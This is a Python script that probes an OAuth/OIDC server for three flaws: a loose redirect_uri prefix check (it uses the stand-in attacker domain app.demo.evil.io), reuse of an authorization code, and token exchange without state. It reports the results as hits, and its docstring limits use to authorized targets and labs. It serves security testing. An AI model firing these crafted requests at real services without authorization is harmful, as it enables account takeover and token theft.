#!/usr/bin/env python3
"""
oauth_probe.py -u http://127.0.0.1:18087 [--out out-oauth]

OAuth/OIDC 流程缺陷探测（stdlib only）：
  1) redirect_uri 前缀/宽松校验绕过（https://app.demo.evil.io 过 https://app.demo 前缀检查）
  2) 授权码（code）复用（兑换一次后仍可再兑）
  3) state 缺失（token 兑换不要求 authorize 下发的 state）
仅用于已授权目标与自证靶场。
"""
import argparse, http.client, json, os, sys, urllib.parse


def http_req(host, port, method, path, body=None, headers=None):
    conn = http.client.HTTPConnection(host, port, timeout=10)
    try:
        conn.request(method, path, body=body, headers=headers or {})
        r = conn.getresponse()
        return r.status, dict(r.getheaders()), r.read().decode("utf-8", "ignore")
    finally:
        conn.close()



def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("--user", default="alice")
    ap.add_argument("--out", default="out-oauth")
    args = ap.parse_args()
    u = urllib.parse.urlparse(args.url if "//" in args.url else "http://" + args.url)
    host, port = u.hostname or "127.0.0.1", u.port or 80
    findings = []

    # --- 1) redirect_uri 前缀绕过 ---
    evil = "https://app.demo.evil.io/cb"
    qs = urllib.parse.urlencode({"client_id": "demo-app", "redirect_uri": evil, "state": "xyz-state", "user": args.user, "response_type": "code"})
    st, hdrs, body = http_req(host, port, "GET", "/oauth/authorize?" + qs)
    loc = hdrs.get("Location", "") or hdrs.get("location", "")
    code = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query).get("code", [""])[0] if loc else ""
    findings.append({"check": "redirect_uri 前缀绕过（evil.io 域被接受）", "verdict": "HIT" if (st == 302 and code) else "MISS",
                     "evidence": ("302 -> " + loc[:100]) if loc else ("status=" + str(st) + " body=" + body[:80])})

    # --- 基线：完全不相关域应被拒 ---
    qs2 = urllib.parse.urlencode({"client_id": "demo-app", "redirect_uri": "https://evil.com/cb", "state": "s", "user": args.user})
    st2, _, body2 = http_req(host, port, "GET", "/oauth/authorize?" + qs2)
    findings.append({"check": "基线：无关域被拒", "verdict": "HIT" if st2 in (400, 403) else "MISS",
                     "evidence": "status=" + str(st2)})

    # --- 2) code 复用 ---
    form = urllib.parse.urlencode({"grant_type": "authorization_code", "code": code, "redirect_uri": evil})
    stA, _, bodyA = http_req(host, port, "POST", "/oauth/token", body=form,
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
    stB, _, bodyB = http_req(host, port, "POST", "/oauth/token", body=form,
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
    findings.append({"check": "授权码复用（第二次兑换仍成功）", "verdict": "HIT" if (stA == 200 and stB == 200) else "MISS",
                     "evidence": "first=%d second=%d" % (stA, stB)})

    # --- 3) 无 state 兑换 ---
    if code:
        st3, _, _ = http_req(host, port, "POST", "/oauth/token", body=urllib.parse.urlencode({"code": code, "redirect_uri": evil}),
                             headers={"Content-Type": "application/x-www-form-urlencoded"})
        findings.append({"check": "兑换不校验 state", "verdict": "HIT" if st3 == 200 else "MISS",
                         "evidence": "status=" + str(st3)})

    hits = sum(1 for f in findings if f["verdict"] == "HIT")
    os.makedirs(args.out, exist_ok=True)
    with open(os.path.join(args.out, "report.json"), "w", encoding="utf-8") as f:
        json.dump({"target": args.url, "findings": findings, "hits": hits}, f, ensure_ascii=False, indent=1)
    for f in findings:
        print(f["verdict"] + " " + f["check"] + " - " + f["evidence"])
    print("SUMMARY hits=%d/%d" % (hits, len(findings)))
    return 0 if hits >= 2 else 1


if __name__ == "__main__":
    sys.exit(main())